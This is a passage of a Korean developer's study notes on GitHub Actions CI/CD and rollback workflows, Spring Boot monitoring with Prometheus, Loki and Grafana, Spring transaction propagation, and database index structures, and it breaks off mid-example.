3. **Workflow 간 의존성**을 어떻게 관리할까?

   (`workflow_call`로 다른 workflow 호출하기)

</aside>

### 1. 빌드 / 테스트/ 배포 프로세스 구분 단위

실무 기준: PR에서 검증, 머지 후에는 배포 프로세스이다.

```java
[PR 생성/업데이트]  →  CI 워크플로우: lint → test → build(검증용, 배포는 안 함)
        │  (모든 체크 통과 + 리뷰 승인 → 머지 가능)
        ▼
[main에 머지]       →  CD 워크플로우: build → 이미지 push → staging 배포
        │
        ▼
[태그/릴리스 또는 수동 승인] → production 배포
```

보통 CI와 CD는 두 파일을 분리한다. (`ci.yml`, `deploy.yml`)

→ 트리거가 다르고 (`PR`, `push/tag`), 권한도 다르기 때문에.

### 2. 장애가 발생하는 경우 롤백 전략

먼저 롤백이 가능하려면 이전 버전이 식별되어야 한다.

- `latest` 태그만 쓰면 안되고, 커밋 SHA로 태그한다.

GitHub Actions에서 이전 이미지로 롤백을 트리거 할 수 있다.

```yaml
# .github/workflows/rollback.yml
name: Rollback
on:
  workflow_dispatch:
    inputs:
      environment:
        type: choice
        options: [staging, production]
        required: true
      image_tag:
        description: "되돌릴 이미지 태그 (예: a1b2c3d)"
        required: true

jobs:
  rollback:
    runs-on: ubuntu-latest
    environment: ${{ inputs.environment }}
    steps:
      - uses: actions/checkout@v4
      - run: ./deploy.sh ${{ inputs.environment }} ${{ inputs.image_tag }}
```

Actions 탭에서 버튼으로 실행한다.

과거 배포 run의 “Re-run jobs”로도 과거의 버전을 다시 배포할 수 있지만, 해당 시점의 워크플로우 정의와 시크릿 상태에 의존하기 때문에, 전용 롤백 워크플로우를 두는 편이다.

### 3. 워크플로우 간 의존성 관리

| 도구 | 단위 | 사용 시점 |
| --- | --- | --- |
| `needs` | 같은 워크플로우 안의 job들 | job의 순서 제어 |
| `workflow_call` 
(Reusable Workflow) | 워크플로우 전체를 함수처럼 호출한다. | 여러 서비스에서 같은 배포 절차를 재사용 할때 |
| `workflow_run` | 워크플로우 A가 끝나면 B를 실행 | 다른 워크플로우의 완료를 이벤트로 받아야할 때 |
| `repository_dispatch` | 다른 저장소의 워크플로우 실행 |  |

**workflow_call 예시**

```yaml
# 재사용 배포 템플릿
# .github/workflows/_deploy.yml
name: Reusable Deploy
on:
  workflow_call:
    inputs:
      environment:
        type: string
        required: true
      image_tag:
        type: string
        required: true
    secrets:
      DEPLOY_TOKEN:
        required: true
    outputs:
      url:
        value: ${{ jobs.deploy.outputs.url }}

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: ${{ inputs.environment }}
    outputs:
      url: ${{ steps.d.outputs.url }}
    steps:
      - id: d
        run: ./deploy.sh ${{ inputs.environment }} ${{ inputs.image_tag }}
        env:
          TOKEN: ${{ secrets.DEPLOY_TOKEN }}
```

**호출하는 쪽**

```yaml
jobs:
  build:
    # ... image_tag output 생성
  staging:
    needs: build
    uses: ./.github/workflows/_deploy.yml # 앞서 선언한 워크플로 그대로 실행
    with:
      environment: staging
      image_tag: ${{ needs.build.outputs.image_tag }}
    secrets: inherit          # 호출자의 시크릿을 그대로 넘김
  production:
    needs: [build, staging]
    uses: ./.github/workflows/_deploy.yml
    with:
      environment: production
      image_tag: ${{ needs.build.outputs.image_tag }}
    secrets: inherit
```

!RDS에 스키마 (`CGV`)를 생성하지 않았어서 2시간 동안 해맸다…

RDS에 스키마 (`CGV`)를 생성하지 않았어서 2시간 동안 해맸다…
</details>

## 6주차 모니터링 & 로그

<details>
<summary>Micrometer, Actuator, Prometheus, Grafana</summary>

```json
[Spring Boot 애플리케이션]                                        [외부]
 Micrometer: 지표를 측정             Actuator: 지표를 노출         Prometheus: 지표를 수집, 저장
 (요청 수, 응답 시간, JVM 메모리)  → GET /actuator/prometheus  ←── 15초마다 긁어감(scrape)
                                                                         ↓
                                                                  Grafana: 그래프, 대시보드
```

### **Micrometer**: 지표를 측정하는 라이브러리

애플리케이션 안에서 숫자를 측정하고 기록하는 `Metric Facade.`

로깅에서 `SLF4J`와 같은 역할이라고 보면된다.

| 로깅 | 메트릭 |
| --- | --- |
| SLF4J | Micrometer |
| Logback | Prometheus, Datadog, CloudWatch 레지스트리 |

코드는 Micrometer API로만 작성하고, 어떤 모니터링 시스템으로 보낼지는 `레지스트리 의존성만 바꿔서 결정`한다. Prometheus에서 Datadog으로 옮겨도 측정 코드는 그대로이다.

**측정 도구 4가지**

- Counter: 계속 증가만 하는 값. (결제 성공 횟수, 에러 발생 수)
- Timer: 걸린 시간과 횟수 (API 응답 시간)
- Gauge: 현재 순간의 값 (현재 커넥션 풀 사용량, 큐 길이)
- DistributionSummary: 시간이 아닌 값의 분포 (결제 금액 분포)

```java
@Service
@RequiredArgsConstructor
public class PaymentService {
    private final MeterRegistry meterRegistry;

    public void confirm(...) {
        Timer.Sample sample = Timer.start(meterRegistry);
        try {
            tossPaymentsClient.confirm(...);
            meterRegistry.counter("payment.confirm", "result", "success").increment();
        } catch (TossApiException e) {
            meterRegistry.counter("payment.confirm", "result", "fail").increment();
            throw e;
        } finally {
            sample.stop(meterRegistry.timer("toss.api.confirm"));
        }
    }
}
```

### Actuator: 애플리케이션 상태를 밖으로 열어 주는 창구

애플리케이션 내부 상태를 HTTP 엔드포인트로 노출한다.

- `/actuator/health`: 앱이 살아 있는지, DB, Redis 연결이 정상인지
- `/actuator/info`: 앱 버전, 빌드 정보
- `/actuator/metrics`: Micrometer가 수집한 지표 목록과 값
- `/actuator/prometheus`: 같은 지표를 Prometheus가 읽을 수 있는 텍스트 형식으로 출력

### Prometheus: 지표를 모아서 저장하는 시계열 DB

애플리케이션 바깥에서 돌아가는 별도 서버. 지표를 시간순으로 저장하는 시계열 DB이다.

Prometheus는 정해진 주기마다 앱의 `/actuator/prometheus`를 직접 호출해서 `Pull`한다.

Prometheus는 저장과 조회, 알림 규칙까지 담당하고, 보기 좋은 대시보드는 보통 `Grafana`가 Prometheus를 **데이터 소스로 연결해서 그린다.**

**설정**

```groovy
dependencies {
    implementation 'org.springframework.boot:spring-boot-starter-actuator'   // Actuator + Micrometer 코어
    runtimeOnly 'io.micrometer:micrometer-registry-prometheus'               // Prometheus 형식 출력
}
```

```yaml
management:
  endpoints:
    web:
      exposure:
        include: health, info, prometheus   # 기본은 health만 열려 있음
```

Actuator 엔드포인트는 외부에 공개하면 안된다.

내부 구조와 지표가 노출되므로, `management.server.port`로 별도 포트를 쓰고 그 포트는 Prometheus만 접근할 수 있게 막거나, Spring Security로 보호해야 한다.
</details>

<details>
<summary>Spring Boot 모니터링 구축기: 로그와 메트릭 수집부터 Grafana 대시보드까지</summary>


## 0. 모니터링 스택 선정 이유

### 메트릭: Prometheus

- 스프링부트와 가장 잘 맞다. Micrometer의 Prometheus registry를 추가하면 코드 없이 `/actuator/promethues`가 생긴다.
- Pull 방식이다.
- PromQL이 강력하다.

대안

- CloudWatch Metrics: 라벨 조합 하나하나가 별도 과금 메트릭이다.
- InfluxDB: 앱이 데이터를 보내는 Push 방식
- Datadog: 유료

### 로그 수집: Alloy + Loki

- Alloy는 Grafana 생태계와 가장 잘 맞고, Loki는 라벨만 인덱싱하고 본문은 압축해서 저장하기에 메모리를 훨씬 적게 쓴다. + Prometheus와 같은 라벨 모델을 써서 `PLG`(Prometheus + Loki + Grafana)의 형태로 주로 쓴다.
- Loki의 대안으로는 Elasticsearch가 있는데, 강력하지만 메모리가 크다.

→ 현재의 문제: Alloy + Loki를 같은 서버에 올리면, 서버가 죽었을 때 원인을 봐야 할 모니터링도 같이 죽는다.

**CloudWatch Logs로 Alloy(수집)와 Loki(저장)의 역할을 모두 대체할 수 있지 않나?**

→ 대체할 수 있다. awslogs 로그 드라이버가 수집, 로그 그룹이 저장, Logs Insights가 검색을 맡는다.

→ 로그는 CloudWatch, 메트릭은 Prometheus로 하게 된다면,

로그는 EC2 외부에 있기때문에 장애 독립성을 확보하고, 메트릭은 PromQL의 장점을 유지할 수 있다. + Alloy와 Loki가 빠져 메모리가 줄어든다.

### 대시보드: Grafana

- Prometheus와 CloudWatch 데이터 소스를 한 화면에서 볼 수 있다.
- 알림 기능이 내장되어 있고 무료이다.

## 1. MDC 필터 생성하기 (로그 수집 목적)

`MdcLoggingFilter`를 생성하여 요청마다 `requestId`, `method`, `uri`를 수집한다.

## 2. JWT 필터에 `memberId` 추가 + 로그 포맷 설정하기 (평문/JSON)

`JwtAuthenticationFilter`에도 `memberId`를 수집한다.

**application.yaml**

```yaml
logging:
	pattern:
		level: "%5p [%X{requestId:-}] [%X{memberId:-}]"
	level:
		org.hibernate.sql: debug
		
# 변경 후 로그. {%X{key:-}는 MDC 값을 꺼내고, 값이 없으면 빈 문자열 출력
# INFO [a1b2c3d4] [12] 1234 --- [nio-8080-exec-3] c.c.s.d.p.s.PaymentService : [결제 승인 완료] orderId=...
```

- 운영 로그 포맷 → JSON 구조화 로깅을 도입한다.

  사람은 평문이 읽기 쉽고, 매트릭이 수집할 때는 JSON이 더 용이하기에.


**docker-compose.yml**

```yaml
spring-app:
	environment:
		SPRING_DATA_REDIS_HOST: redis
		SPRING_DATA_REDIS_PORT: 6379
		TZ: Asia/Seoul
		# 운영 로그를 JSON(logstash 형식)으로 출력해 MDC 값을 필드로 남긴다.
		LOGGING_STRUCTURED_FORMAT_CONSOLE: logstash
		# show-sql은 System.out으로 직접 출력되어 JSON 로그를 깨뜨리므로 운영에서는 끈다.
		SPRING_JPA_SHOW_SQL: "false"
```

- 스프링 부트가 지원하는 `logstash`, `ecs`, `gelf` 중 `logstash` 인 이유
    1. Alloy 설정이 단순해져서

       `level`을 Loki 레벨로 올릴 때, `logstash`는 최상위 `level` 필드를 그래도 쓰면 된다. 하지면 ECS는 중첩된 `log.level` 경로를 지정해야 한다.

    2. 쿼리가 짧아진다.

       Grafana에서 `| json | level="ERROR"`처럼 MDC 키와 기본 필드를 원래 이름 그대로 쓴다.

    3. ECS의 장점은 `Elastic` 생태계에서 유리하다. (`Kibana`, `Elastic APM` 등)
    - **ECS (Elastic Common Schema)**

      특징: `log.level`, `process.pid`, `service.name`처럼 의미별로 묶인 계층형 필드명

      장점: 필드 이름이 업계 표준 스키마라서, Elasticsearch와 Kibana에서 별도 매핑 없이 대시보드, 검색, APM 연동이 된다.

      단점: 필드가 많고 중첩되어 로그 한 줄이 가장 길다. Elastic 생태계 밖에서는 스키마 이점이 줄어든다.


    ```json
    {
    	"@timestamp":"2026-11-18T07:58:00.123Z",
    	"log":{
    		"level":"INFO",
    		"logger":"com.sudam.PaymentService"
    	},
    	"process":{
    		"pid":1234,
    		"thread":{
    			"name":"http-nio-8080-exec-1"
    			}
    		},
    	"service":{
    		"name":"cgv-api"
    	},
    	"message":"[결제 요청 등록] orderId=CGV-1",
    	"ecs":{
    		"version":"8.11"
    		}
    	}
    ```
    
    - **Logstash**
        
        특징: `@timestamp`, `@version`, `@message`처럼 평평한 단일 레벨 필드
        
        장정: 구조가 가장 단순하고 읽기 쉽다. 오래 쓰여 온 형식이라 Logstatch, Loki, Datadog 등 대부분의 수집 도구가 무리 없이 받는다.
        
        단점: 표준 스키마가 아니다. Elasticsearch에서 ECS 기반 기능을 쓰려면 변환 필요
        
    
    ```json
    {
    	"@timestamp":"2026-11-18T16:58:00.123+09:00",
    	"@version":"1",
    	"message":"[결제 요청 등록] orderId=CGV-1",
      "logger_name":"com.sudam.PaymentService",
      "thread_name":"http-nio-8080-exec-1",
      "level":"INFO",
      "level_value":20000
    }
    ```
    
    - **GELF (Graylog Extended Log Format)**
        
        특징: `version`, `level`, `timestamp`이 기본 필드
        
        장점: Graylog의 GELF 입력이 그대로 이해하는 형식이라, 파싱 규칙없이 수집
        
        단점: Graylog 전용


## 3. Actuator + Prometheus 메트릭 노출하기 + Security 허용하기

**build.gradle**

```groovy
// 모니터링 (메트릭 노출)
implementation 'org.springframework.boot:spring-boot-starter-actuator'
runtimeOnly 'io.micrometer:micrometer-registry-prometheus'
```

- Actuator → 앱 상태를 HTTP 엔드포인트(`/actuator/**`)로 노출한다.
- Mircrometer 메트릭을 Prometheus 텍스트 형식으로 바꿔 `/actuator/prometheus`에 노출한다.

**application.yaml**

```yaml
management:
  server:
    # Actuator를 서비스 포트와 분리하고, compose에서 외부에 공개하지 않는다.
    port: 8081
  endpoints:
    web:
      exposure:
        # env, heapdump 등은 비밀값이 노출될 수 있으므로 필요한 것만 연다.
        include: health, prometheus
  metrics:
    tags:
	    # 모든 메트릭에 공통 태그(application="spring-cgv") 추가
      application: ${spring.application.name}
    distribution:
      percentiles-histogram:
        # p95, p99 계산을 위한 응답 시간 히스토그램
        http.server.requests: true
```

- Actuator를 서비스 포트와 분리하는 이유
    1. 보안: 포트를 나눠 로드밸런서에서 8081을 아예 열지 않으므로써 외부 접근을 차단한다. 오직 내부망에서 Prometheus가 8081 포트로만 접근한다.
    2. 서비스용 설정과 섞이지 않고, 서비스 부하와 분리된다.
- 포트를 분리함으로서 생기는 일

  스프링부트는 Actuator 전용 자식 컨텍스트를 하나 더 만들고, 거기에 `두 번째 내장 Tomcat`을 붙여 8081에서 리스닝하게 된다. 그래서 8081의 `/acutator/prometheus`가 메인 쪽 `MeterRegistry`에 쌓인 값을 출력할 수 있고 `/actuator/health`를 통해 DB, 애플리케이션 상태를 확인할 수 있다.

  → 즉, 같은 프로세스라서 빈을 공유하게 된다.


SecurityConfig에 `/actuator/health`, `/actuator/prometheus` 경로 열기

## 4. 비즈니스 메트릭 구축하기

**메트릭을 한 곳으로 모으기 (PaymentMetrics)**

```java
@Component
public class PaymentMetrics {

    private static final String SEAT_HOLD = "seat.hold";

    private final Map<SeatHoldResult, Counter> seatHoldCounters = new EnumMap<>(SeatHoldResult.class);

    public PaymentMetrics(MeterRegistry registry) {

        // 미리 등록해 두면 아직 한 번도 발생하지 않은 결과도 0으로 노출되어 비율 계산이 끊기지 않는다.
        for (SeatHoldResult result : SeatHoldResult.values()) {
            seatHoldCounters.put(result, Counter.builder(SEAT_HOLD)
                    .description("좌석 선점 시도 결과")
                    .tag("result", result.getTag())
                    .register(registry));
        }
    }

    /***
     * 함수 기능: 좌석 선점 시도 결과를 기록한다.
     * @param result 선점 결과
     */
    public void seatHold(SeatHoldResult result) {
        seatHoldCounters.get(result).increment();
    }
}
```

**SeatRepository**

```java
/**
 * 선택한 좌석을 결제가 끝날 때까지 선점한다.
 * @return 모두 선점하면 true, 하나라도 이미 선점되어 있거나 락을 못 잡으면 false
 */
public boolean hold(Long screeningId, List<SeatPosition> seats, String orderId) {

    ...

    // 예외로 빠져나가면 이 값 그대로 기록된다
    SeatHoldResult result = SeatHoldResult.STORE_UNAVAILABLE;

    try {
        locked = multiLock.tryLock(LOCK_WAIT_SECONDS, TimeUnit.SECONDS);
        if (!locked) {
            result = SeatHoldResult.LOCK_TIMEOUT;
            return false;
        }

        List<String> keys = seats.stream().map(seat -> key(screeningId, seat)).toList();

        // MGET: 하나라도 값이 있으면 이미 선점된 좌석
        List<String> holders = redisTemplate.opsForValue().multiGet(keys);
        if (holders != null && holders.stream().anyMatch(Objects::nonNull)) {
            result = SeatHoldResult.ALREADY_HELD;
            return false;
        }

        keys.forEach(k -> redisTemplate.opsForValue().set(k, orderId, HOLD_TTL));
        result = SeatHoldResult.SUCCESS;
        return true;
    } catch ...
      finally {
        paymentMetrics.seatHold(result);   // 모든 경로에서 정확히 한 번 기록
	      // ...
    }
}
```

1. `PaymentMetrics` 생성자가 `MeterRegistry`에 카운터 4개를 등록하여 메모리에 저장한다.

   각 카운터는 앱이 시작된 뒤 누적된 횟수만 들고있다.

    ```java
    seat.hold [result=success] -> 10
    seat.hold [result=already_held] -> 3
    seat.hold [result=lock_timeout] -> 0
    ```

2. Prometheus가 `GET spring-app:8081/actuator/prometheus`를 호출하면, 그 순간의 값이 Prometheus 텍스트 형식으로 나간다.
3. Prometheus가 라벨 조합 하나를 시계열로 저장한다.

   결과가 4종이니 시계열 4개가 생긴다.

4. PromQL로 최근 N분간 결과별 발생 횟수처럼 “구간 동안 얼마나 늘었나”로 결과를 보여준다.

## 5. 모니터링 인프라: Prometheus, Loki, Alloy, Grafana

**모니터링 구조도**

![img_2.png](img_2.png)

| 서비스 | 역할 | 매트릭/로그 흐름 |
| --- | --- | --- |
| prometheus | 메트릭 수집 및 저장 | pull해서 가져옴 |
| alloy | 로그 수집 에이전트 | Docker에서 앱 로그를 읽어 Loki로 보냄 (push) |
| loki | 로그 저장 | 받은 로그 저장 |
| grafana | 대시보드 | Prometheus와 Loki를 통해 화면 그림 |
</details>

## 7주차 캐싱 & 최적화

<details>
<summary>최적화 & 캐싱</summary>

# 1. Transaction

## a. Transaction이란?

데이터베이스의 상태를 변경하기 위해 수행하는 `논리적인 작업의 단위`

→ 즉, 여러 쿼리를 논리적으로 `하나의 작업`으로 묶어주는 것이다.

또한, 하나의 트랜잭션은 All or Nothing이다.

- 커밋: 트랜잭션으로 묶인 모든 쿼리가 성공 → 쿼리 결과를 실제 DB에 반영
- 롤백: 쿼리 결과를 취소. DB를 트랜잭션 시작 이전 상태로 되돌림.

## b. Transaction Propagation (트랜잭션 전파)

**트랜잭션이 걸린 메서드가 또 다른 트랜잭션 메서드를 호출할 때, 안쪽 메서드가 바깥 트랜잭션에 어떻게 참여할지를 정하는 규칙**

```java
@Transactional
public void confirm(...){ // 바깥 트랜잭션
	paymentRepository.save(...);
	reservationService.confirm(...); // 여기도 @Transactional. 같이 묶을까? 따로 갈까?
}
```

**핵심 개념**

- 물리 트랜잭션: 실제 DB 커넥션에서 일어나는 `BEGIN ... COMMIT/ROLLBACK`
- 논리 트랜잭션: `@Transactional` 메서드 하나하나가 만드는 범위

```java
Paymentservice.confirm() ← 논리 트랜잭션 1
    ├── ReservationService.confirm()  ← 논리 트랜잭션 2

둘 다 Connection 하나 공유 = 물리 트랜잭션 1개, COMMIT은 한 번
근데 Spring은 둘을 각각 논리 트랜잭션으로 관리
```

기본 전파(`REQUIRED`)에서는 다음 두 가지 규칙이 모든 것을 결정한다.

1. 모든 논리 트랜잭션이 커밋되어야 물리 트랜잭션이 커밋된다.
2. 논리 트랜잭션 하나라도 롤백되면 물리 트랜잭션 전체가 롤백된다.

그리고 실제 `COMMIT/ROLLBACK`은 트랜잭션을 처음 시작한 쪽(신규 트랜잭션)만 수행한다. 안쪽에서 참여한 메서드가 끝날 때는 아무것도 커밋하지 않는다.

## c. 7가지 전파 속성

| 속성 | 바깥 트랜잭션이 있을 때 | 없을 때 |
| --- | --- | --- |
| `REQUIRED` (기본값) | 참여한다 | 새로 시작한다 |
| `REQUIRES_NEW` | 바깥을 보류하고 새로 시작한다 | 새로 시작하낟 |
| `NESTED` | 세이브포인트를 만들고 중첩한다 | 새로 시작한다 |
| `SUPPORTS` | 참여한다 | 트랜잭션 없이 실행한다 |
| `MANDATORY` | 참여한다 | 예외를 던진다 |
| `NOT_SUPPORTED`  | 바깥을 보류하고 트랜잭션 없이 실행한다 | 트랜잭션 없이 실행한다 |
| `NEVER` | 예외를 던진다 | 트랜잭션 없이 실행한다 |

실무에서 자주 쓰는 건 `REQUIRED`, `REQUIRES_NEW`, 가끔 `MANDATORY`, `SUPPORTS` 정도이다.

### **c-1. REQUIRED: 있으면 참여, 없으면 시작**

가장 흔한 경우. `@Transactional`만 붙이면 default로 속성이 정해진다.

```java
@Service
public class PaymentService {
    @Transactional
    public void confirm(String orderId) {
        Payment payment = paymentRepository.findByOrderId(orderId).orElseThrow();
        payment.approve();
        reservationService.confirm(payment);     // 같은 트랜잭션에 참여
    }
}

@Service
public class ReservationService {
    @Transactional   // REQUIRED
    public void confirm(Payment payment) {
        reservationRepository.save(Reservation.confirmed(payment));
    }
}
```

결제 승인과 예매 확정이 하나의 물리 트랜잭션으로 묶인다.

예매 저장 중 예외가 발생하면 결제 승인도 함께 롤백된다.

**함정: 안쪽 예외를 바깥에서 잡으면**

```java
@Transactional
public void confirm(String orderId) {
    payment.approve();
    try {
        reservationService.confirm(payment);   // 안에서 RuntimeException 발생
    } catch (RuntimeException e) {
        log.warn("예매 확정 실패, 결제는 유지");   // 잡았으니 커밋되겠지?
    }
}
```

결과는 커밋이 아니라 다음과 같은 예외가 발생한다.

```java
UnexpectedRollbackException: Transaction silently rolled back because 
it has been marked as rollback-only
```

`reservatioService.confirm()`에서 런타임 예외가 프록시를 통과하는 순간, 스프링은 **물리 트랜잭션에 “rollback-only” 표시**를 남긴다.

안쪽은 참여자라 직접 롤백할 권한이 없어서 표시만 해 두는 것이다. 바깥이 예외를 잡고 정상 종료해서 커밋을 시도해도, `rollback-only` 표시를 보고 롤백한 뒤 예외를 던진다. 전파 규칙 2번(`하나라도 롤백되면 전체 롤백`)이 지켜지는 것.

안쪽 실패와 무관하게 바깥을 커밋하고 싶다면 다음의 `REQUIRES_NEW`가 필요하다.

### c-2. REQUIRES_NEW: 항상 별도의 트랜잭션

바깥 트랜잭션을 **잠시 보류**하고, **새 커넥션으로 완전히 독립된 물리 트랜잭션**을 시작한다.

**예시: 결제 실패 이력은 무조건 남기기**

결제 승인이 실패해서 본 트랜잭션이 롤백되더라도, “언제 누가 왜 실패했는지”는 남아야 한다.

```java
@Service
public class PaymentService {
    @Transactional
    public void confirm(String orderId, String paymentKey, int amount) {
        Payment payment = paymentRepository.findByOrderId(orderId).orElseThrow();
        try {
            tossPaymentsClient.confirm(paymentKey, orderId, amount);
            payment.approve();
        } catch (TossApiException e) {
            paymentFailureLogger.record(orderId, e.getCode());   // 별도 트랜잭션으로 커밋
            throw new PaymentException(PaymentErrorCode.PAYMENT_CONFIRM_FAILED);   // 본 트랜잭션은 롤백
        }
    }
}

@Service
public class PaymentFailureLogger {
    @Transactional(propagation = Propagation.REQUIRES_NEW)
    public void record(String orderId, String code) {
        failureHistoryRepository.save(new PaymentFailureHistory(orderId, code));
    }
}
```

```java
커넥션 1: BEGIN ─ 결제 조회 ─ (보류) ············ (재개) ─ ROLLBACK
커넥션 2:                   BEGIN ─ 실패 이력 저장 ─ COMMIT ✅
```

바깥이 롤백돼도 실패 이력은 이미 커밋되어 남는다. 반대로 실패 이력 저장이 실패해도, 그 예외를 바깥에서 잡으면 바깥 트랜잭션은 영향을 받지 않는다.

감사 로그, 실패 기록, 알림 발송 내역처럼 **본 작업의 성패와 상관없이 남아야 하는 데이터**에 쓴다.

**주의 1: 예외는 여전히 전파된다**

트랜잭션이 분리된 것이지 예외가 사라진 건 아니다. 안쪽에서 던진 예외를 바깥에서 잡지 않으면 바깥도 그 예외 때문에 롤백된다.

**주의 2: 한 요청이 커넥션 2개를 쓴다**

바깥 커넥션은 보류 중에도 반납되지 않는다.

HikariCP 풀이 10개인데 동시에 10개 요청이 바깥 트랜잭션으로 커넥션을 하나씩 잡고, 모두 안쪽 `REQUIRES_NEW`에서 두 번째 커넥션을 기다리면 **아무도 진행하지 못하는 교착 상태**가 된다.

→ 해결 방법: 커넥션 두 개를 동시에 쥐지 않게 구조를 바꾼다.

실패 이력은 바깥 트랜잭션이 끝난 뒤에 남겨도 충분하다. 트랜잭션이 없는 상위 클래스에서 조율하면, 실패 이력을 저장하는 시점에는 이미 첫 커넥션이 반납된 상태이다.

**주의 3: 바깥이 잡은 락을 안쪽이 기다린다**

```java
@Transactional
public void outer() {
    seatRepository.findByIdForUpdate(1L);   // 행 락 획득 (커넥션 1)
    inner.updateSeat(1L);                   // REQUIRES_NEW (커넥션 2)가 같은 행 수정 시도
}
```

커넥션 2는 커넥션 1의 락이 풀리길 기다리는데, 커넥션 1은 커넥션 2가 끝나야 진행된다.

**같은 행을 다루는 작업에는 `REQUIRES_NEW`를 쓰지 않아야 한다.**

### c-3. MANDATORY: 반드시 바깥 트랜잭션 안에서만

```java
@Service
public class ReservationService {
    @Transactional(propagation = Propagation.MANDATORY)
    public void confirm(Payment payment) {
        reservationRepository.save(Reservation.confirmed(payment));
    }
}
```

트랜잭션 없이 호출되면 바로 예외가 난다.

```java
IllegalTransactionStateException: 
No existing transaction found for transaction marked with propagation 'mandatory
```

“예매 확정은 반드시 결제 승인과 같은 트랜잭션에서만 일어나야 한다”는 **설계 의도를 코드로 강제할 때 사용한다.**

누군가 컨트롤러에서 `reservationService.confirm()`을 단독으로 호출하면, 결제 없이 예매가 확정되는 대신 즉시 실패한다.

`REQUIRED`와 같이, 안쪽과 바깥은 운명을 같이한다. 하지만, `REQUIRED`는 단독 실행 가능하지만,  `MANDATORY는`, 바깥 없이 단독 실행되는 경우를 막는다.

### c-4. SUPPROTS: 있으면 타고, 없으면 그냥 실행

```java
@Transactional(propagation = Propagation.SUPPORTS, readOnly = true)
public List<Screening> findScreenings(Long movieId) {
    return screeningRepository.findByMovieId(movieId);
}
```

트랜잭션 안에서 호출되면 같은 영속성 컨텍스트를 공유해 방금 변경한 데이터를 볼 수 있고,

단독으로 호출되면 트랜잭션 없이 조회한다.

조회 전용 메서드에 쓰이지만, 실무에서는 단순하게 `@Transactional(readOnly=true)`를 쓰는 경우가 더 많다.

# 2. DB 인덱스

**인덱스란?**

DB 테이블에 대한 검색 성능의 속도를 높여주는 자료 구조

→ `특정 컬럼을 기준으로 미리 정렬해둔 표`

인덱스는 **어떤 자료구조로 값을 정리해 두었는가**에 따라 잘하는 일이 완전히 달라진다.

같은 컬럼에 인덱스를 걸어도 **B-Tree는 범위 검색**이 빠르고, **Hash는 정확히 일치하는 값**만 빠르고, **비트맵은 여러 조건**을 조합할 때 빠르다.

그래서 “어떤 쿼리를 빠르게 하고 싶은가”를 기준으로 이해하는 게 핵심이다.

## a. DB에서 사용하는 인덱스의 종류와 특징, 상황별 인덱스 활용 방안

| 종류 | 자료구조 | 잘하는 것 | 대표 사용처 |
| --- | --- | --- | --- |
| B-Tree (B+ Tree) | 정렬된 균형 트리 | 일치, 범위, 정렬 | 모든 RDB의 기본 인덱스 |
| Hash | 해시 테이블 | 정확히 일치 | MySQL 메모리 엔진, PostgresQL |
| Bitmap | 값별 비트 배열 | 낮은 카디널리티 + 조건 조합 | Oracle, 데이터 웨어하우스 |
| Full-text | 역색인 (단어 → 행 목록) | 본문 단어 검색 | 게시글, 상품명 검색 |
| R-Tree | 영역(사각형) 트리 | 공간 검색 | 위치 기반 검색 |

### a-1. B+ Tree 인덱스

**구조**

```java
                    [ 100 | 200 ]                ← 루트: 길 안내만
                   /      |      \
        [ 30 | 60 ]   [ 130 | 170 ]   [ 230 | 260 ]   ← 브랜치: 길 안내만
         /  |  \        ...              ...
   [10,20]↔[30,45]↔[60,80]↔ ... ↔[260,290]     ← 리프: 실제 키가 정렬된 채로, 옆 노드와 연결
```

**특징**

- **항상 균형**: 루트에서 어느 리프까지 가든 깊이가 같다. 그래서 어떤 값을 찾든 성능이 일정하다.
- **정렬 상태 유지:** 리프의 키가 항상 정렬되어 있다.
- **리프끼리 연결 리스트**: 시작 지점만 찾으면 옆으로 쭉 읽어 나가면 된다.

**잘하는 것**

```java
WHERE screening_id = 15                         -- 일치
WHERE start_time BETWEEN '2026-11-23' AND '2026-11-24'   -- 범위
ORDER BY start_time                             -- 이미 정렬되어 있으니 정렬 생략
WHERE title LIKE '오디%'                         -- 앞부분이 고정된 LIKE
```

**못하는 것**

```java
WHERE title LIKE '%세우스'          -- 앞이 비어 있으면 어디서 시작할지 모름 → 전체 탐색
WHERE DATE(start_time) = '2026-11-23'   -- 컬럼을 함수로 감싸면 정렬 순서를 못 씀
WHERE gender = 'M'                  -- 값 종류가 너무 적으면 인덱스를 타도 절반을 읽어야 해서 효과 없음
```

**복합 인덱스와 왼쪽 우선 규칙**

여러 컬럼으로 만들면 **첫 번째 컬럼으로 정렬하고, 같으면 두 번째로 정렬한 상태가 된다.**

전화번호 부가 “성 → 이름” 순으로 정렬된 것과 같다.

**클러스터드 인덱스**

InnoDB는 **PK 인덱스의 리프에 행 데이터 전체가 들어있다.** 테이블 자체가 PK 순서로 정렬된 B+Tree.

반면 다른 인덱스(세컨더리 인덱스)의 리프에는 **PK 값**만 들어있다.

그래서 세컨더리 인덱스로 찾으면 PK를 얻은 뒤 → 클러스터드 인덱스를 한 번 더 탐색한다.

```java
SELECT * FROM payment WHERE order_id = 'CGV-1';

1) order_id 인덱스 탐색 → PK = 42 획득
2) PK 인덱스 탐색 → 42번 행 전체 읽기
```

필요한 컬럼이 전부 인덱스 안에 있으면 2번을 건너뀌는데, 이걸 **커버링 인덱스**라고 하고 `EXPLAIN`에 `Using index`로 표시된다.

**단점**

- 쓰기마다 정렬을 유지해야 해서 INSERT, UPDATE, DELETE가 느려진다. 인덱스가 많을수록 더 느려진다.
- 노드가 꽉 차면 분할이 일어난다.

### a-2. Hash 인덱스

키를 해시 함수에 넣어 나온 값으로 **바로 위치를 찾아가는 구조**이다.

```java
hash("CGV-3f9c") → 버킷 7 → [CGV-3f9c → 행 위치]
hash("CGV-a1b2") → 버킷 2 → [CGV-a1b2 → 행 위치]
```

**장점**

- 정확히 일치하는 검색이 **O(1)**로, 이론상 B-Tree보다 빠르다.
- 키가 길어도 해시값만 저장하므로 인덱스가 작을 수 있다.

**단점**

해시는 값을 흩뿌리기 때문에 **순서 정보가 완전히 사라진다.**

### a-3. 비트맵 인덱스

**값마다 비트 배열을 하나씩 만들어서,** 각 행이 그 값을 가지는지 0과 1로 표시한다.

```java
행 번호:          1  2  3  4  5  6  7  8
status=DONE      1  0  1  1  0  0  1  0
status=CANCELED  0  1  0  0  0  1  0  0
status=READY     0  0  0  0  1  0  0  1

age_group=ADULT  1  1  0  1  1  0  1  0
age_group=TEEN   0  0  1  0  0  1  0  1
```

**장점**

여러 조건을 비트 연산으로 한 번에 조합할 수 있다.

```java
WHERE status = 'DONE' AND age_group = 'ADULT'
```

```java
DONE   1 0 1 1 0 0 1 0
ADULT  1 1 0 1 1 0 1 0
